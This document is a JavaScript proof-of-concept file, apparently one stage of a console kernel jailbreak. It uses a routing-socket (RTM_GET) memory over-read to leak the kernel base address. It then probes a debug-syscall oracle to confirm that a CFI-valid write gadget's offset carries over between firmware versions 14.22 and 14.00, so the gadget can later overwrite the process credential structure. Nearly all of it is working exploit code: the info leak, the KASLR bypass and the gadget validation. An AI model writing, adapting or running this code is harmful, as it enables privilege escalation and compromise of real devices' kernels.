// RVA-TRANSFER VALIDATOR via the mdbg cmd-0x21 oracle (attacks the master blocker directly).
//
// The whole jailbreak reduces to one write into cred, fired through the F7/F15 CFI-valid write
// gadget sub_806377a0 (RVA 0x4277a0). Clang CFI means the forged fn-ptr must be a REAL 14.00
// .text target, so we need the gadget's EXACT 14.00 address = KERNEL_BASE + RVA — but we only
// have the 14.22 RVA, and it's unknown whether 14.22 RVAs transfer to the 14.00 console.
//
// This measures that transfer directly and crash-free. debug_rwmem (IDA-confirmed) resolves the
// target via proc pmap + physical window + uiomove; unmapped => errno14, never a panic; kernel
// VAs readable (kernel in the proc pmap top-half). cmd 0x21 compares the 2 read bytes to 0xCD41.
// We precomputed 14.22 .text offsets whose bytes are `CD 41`. For each, oracle-test base + RVA:
//   errno35 => mapped & ==0xCD41 => 14.00 AGREES with 14.22 here.
//   ret 0   => mapped & !=0xCD41 => 14.00 DIFFERS (code shifted/changed here).
//   errno14 => unmapped          => region ABSENT/shifted.
// High AGREE rate (esp. anchors bracketing the gadget) => the 14.22 RVA map, gadget included,
// transfers to 14.00 => F7/F15 can be fired at KERNEL_BASE + 0x4277a0.
//
// poc_run: proven Finding-12 RTM_GET leak -> KERNEL_SLIDE/KERNEL_BASE.
// poc_main: compute base, then oracle loop. native_call runs a capture phase that throws
// NATIVE_RETURN_ADDRESS/STACK_CAPTURE_* BEFORE the real syscall (call.js), so each call is wrapped
// in a side-effect-safe retry (the dce_f7errno technique). NON-DESTRUCTIVE: read-only oracle.
// Beacons: RVAM.

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

const AF_ROUTE = 17;
const SOCK_RAW = 3;
const RTM_VERSION = 5;
const RTM_GET = 4;
const RTA_DST = 0x1;
const RTA_GENMASK = 0x8;
const RTA_AUTHOR = 0x40;
const RTM_HDR = 0x98;
const RTM_SEQ_MAGIC = 0x13371337;
const MSG_DONTWAIT = 0x80;
const SO_USELOOPBACK = 0x40;
const SYS_WRITE = 0x4;
const SYS_RECVFROM = 0x1d;
const SYS_SOCKET = 0x61;
const SYS_SETSOCKOPT = 0x69;
const SYS_NANOSLEEP = 0xf0;

const GUARD_UNSLID = 0xffffffff83b5c310n;
const TEXT_BASE_UNSLID = 0xffffffff80210000n;

const MDBG_SYS = 601;
const MDBG_ORACLE = 0x21;
const GADGET_RVA = 0x4277a0; // F7/F15 CFI-valid write gadget sub_806377a0

// 14.22 .text offsets whose bytes == CD 41. Near-gadget (|rva-0x4277a0| <= 0x80000) brackets the
// gadget tightly; the rest is a spread across .text for the global agreement rate.
const NEAR = [
  0x3b376c, 0x3bba11, 0x3bc7a8, 0x3bc980, 0x3be21a, 0x3be7fd, 0x3bf001, 0x3c2c01, 0x3ca26f, 0x3d909d,
  0x3dd4a0, 0x3f4211, 0x3fc346, 0x417ac0, 0x424434, 0x4318a6, 0x4318ae, 0x45f1e6, 0x466b87, 0x47738f,
  0x498b56, 0x4990bc, 0x4a629e,
];
const SPREAD = [
  0x279801, 0x2ae596, 0x2bfbc2, 0x2fc390, 0x30c319, 0x33475c, 0x3464ab, 0x360e6f, 0x37f0f0, 0x399cd3,
  0x4c6831, 0x4fbc56, 0x535f28, 0x580466, 0x5e7ac6, 0x605ab2, 0x624ca7, 0x676654, 0x6cdae4, 0x734c6c,
  0x758e6f, 0x788a8d, 0x7be0c8, 0x82f838, 0x892262, 0x8c62a2, 0x91550c, 0x929126, 0x96aad5, 0x9e37d5,
  0xa66ef3, 0xad5d73, 0xb12c10, 0xb4d6b7, 0xbe6ef6, 0xc15ad7, 0xc502b6, 0xc85195, 0xca5046, 0xcce1d5,
];

function capture_retryable(msg) { return /NATIVE_RETURN_ADDRESS|STACK_CAPTURE/.test(msg); }

// side-effect-safe retry wrapper (capture precedes the trigger in call.js)
function sc(id, args) {
  for (let i = 0; i < 16; i++) {
    try { return Number(native_syscall(id, args)); }
    catch (e) { if (!capture_retryable(String((e && e.message) || e))) throw e; }
  }
  throw new Error('CAPTURE_RETRY_EXHAUSTED');
}
function errno_now() {
  let ep;
  for (let i = 0; i < 16; i++) {
    try { ep = native_call(native_context.targets.errno_fn, []); break; }
    catch (e) { if (!capture_retryable(String((e && e.message) || e))) throw e; if (i === 15) return 'cap-exhausted'; }
  }
  const epn = typeof ep === 'bigint' ? Number(ep) : ep;
  if (!epn || epn <= 0x1000) return 'bad-ptr';
  try { return read_uint32(read_memory(epn, 4, 'RVAM'), 0); } catch (e) { return 'read-fail'; }
}

// classify one oracle probe of a CD41 anchor: 'A'=agree, 'D'=differ, 'X'=absent, '?e'=other
function oracle(addr) {
  const r = sc(MDBG_SYS, [MDBG_ORACLE, 0, addr]);
  if (r === 0) return 'D'; // mapped, bytes != 0xCD41
  const e = errno_now();
  if (e === 35) return 'A'; // mapped, bytes == 0xCD41
  if (e === 14) return 'X'; // unmapped
  return `?${e}`;
}

let leak_state = null;

function build_rtm_get() {
  const dst_off = RTM_HDR;
  const genmask_off = dst_off + 0x10;
  const author_off = genmask_off + 0x100;
  const author_len = 0xff;
  const msglen = author_off + 0x100;

  const msg = malloc(msglen);
  write16(msg + 0x00, msglen);
  write8(msg + 0x02, RTM_VERSION);
  write8(msg + 0x03, RTM_GET);
  write16(msg + 0x04, 0);
  write32(msg + 0x08, 0);
  write32(msg + 0x0c, RTA_DST | RTA_GENMASK | RTA_AUTHOR);
  write32(msg + 0x14, RTM_SEQ_MAGIC);
  write8(msg + dst_off + 0x00, 0x10);
  write8(msg + dst_off + 0x01, AF_INET);
  write32(msg + dst_off + 0x04, 0x0100007f);
  write8(msg + genmask_off + 0x00, 0xff);
  write8(msg + author_off + 0x00, author_len);
  write8(msg + author_off + 0x01, AF_INET6);
  return { msg, msglen };
}

function poc_run() {
  const backing = native_context.stage.backing;
  const { msg, msglen } = build_rtm_get();
  const reply_cap = 0x800;
  const reply = malloc(reply_cap);
  const one = malloc(4);
  write32(one, 1);
  const ts = malloc(0x10);
  write64(ts + 0, 0);
  write64(ts + 8, 10000000);

  leak_state = { backing, reply_off: reply - backing, reply_cap, msglen };

  const sock = poc_syscall(SYS_SOCKET, [AF_ROUTE, SOCK_RAW, 0]);
  sock.socket = true;
  const opt = poc_syscall(SYS_SETSOCKOPT, [0, SOL_SOCKET, SO_USELOOPBACK, one, 4]);
  opt.fd = true;
  const wr = poc_syscall(SYS_WRITE, [0, msg, msglen]);
  wr.fd = true;
  const nap = poc_syscall(SYS_NANOSLEEP, [ts, 0]);
  const rd = poc_syscall(SYS_RECVFROM, [0, reply, reply_cap, MSG_DONTWAIT, 0, 0]);
  rd.fd = true;
  return [sock, opt, wr, nap, rd];
}

function poc_main() {
  if (!leak_state) {
    beacon('RVAM', 'leak_state missing');
    flush_beacons();
    return;
  }
  const s = leak_state;
  const len = s.reply_cap;
  const bytes = new Uint8Array(len);
  for (let i = 0; i < len; i++) bytes[i] = stage_view.getUint8(s.reply_off + i);

  let author = -1;
  for (let i = RTM_HDR; i + 1 < len; i++) {
    if (bytes[i] === 0xff && bytes[i + 1] === 0x1c) { author = i; break; }
  }
  if (author < 0) {
    beacon('RVAM', 'AUTHOR sockaddr not found (F12 over-read did not fire); retry');
    flush_beacons();
    return;
  }
  const readq = (o) => {
    let v = 0n;
    for (let k = 7; k >= 0; k--) v = (v << 8n) | BigInt(bytes[o + k] | 0);
    return v;
  };

  let base = null;
  if (author + 0xa8 + 8 <= len) {
    const r15 = readq(author + 0xa8);
    const sl = r15 - GUARD_UNSLID;
    const aligned = (sl & 0xffffn) === 0n && sl > 0n;
    if (aligned) base = TEXT_BASE_UNSLID + sl;
    beacon('RVAM', `KBASE slide=0x${sl.toString(16)} base=0x${(TEXT_BASE_UNSLID + sl).toString(16)} aligned=${aligned ? 1 : 0}`);
    flush_beacons();
  }
  if (base === null) {
    beacon('RVAM', 'slide not aligned — cannot derive KERNEL_BASE; retry boot');
    flush_beacons();
    return;
  }

  // sanity: gadget-region mapped? (not a CD41 anchor: mapped=>D, shifted-away=>X)
  const gcls = oracle(base + BigInt(GADGET_RVA));
  beacon('RVAM', `gadget 0x4277a0 @0x${(base + BigInt(GADGET_RVA)).toString(16)} -> ${gcls} (D=mapped X=absent A=cd41)`);
  flush_beacons();

  const tally = (label, rvas) => {
    let a = 0, d = 0, x = 0, o = 0;
    const detail = [];
    for (let i = 0; i < rvas.length; i++) {
      const c = oracle(base + BigInt(rvas[i]));
      if (c === 'A') a++; else if (c === 'D') d++; else if (c === 'X') x++; else o++;
      detail.push(`${rvas[i].toString(16)}:${c}`);
      flush_beacons();
    }
    beacon('RVAM', `${label} n=${rvas.length} AGREE=${a} differ=${d} absent=${x} other=${o} rate=${((a / rvas.length) * 100).toFixed(0)}%`);
    beacon('RVAM', `${label}-detail ${detail.join(' ')}`);
    flush_beacons();
    return { a, n: rvas.length };
  };

  const near = tally('NEAR', NEAR);
  const spread = tally('SPREAD', SPREAD);
  const tot = near.a + spread.a, totn = near.n + spread.n;
  beacon('RVAM', `VERDICT overall AGREE=${tot}/${totn} (${((tot / totn) * 100).toFixed(0)}%). high+near-gadget AGREE => 14.22 RVA map transfers => fire F7/F15 at base+0x4277a0 (write cred+0x60 bit62). A=cd41-present(match) D=mapped-mismatch X=unmapped`);
  flush_beacons();
}
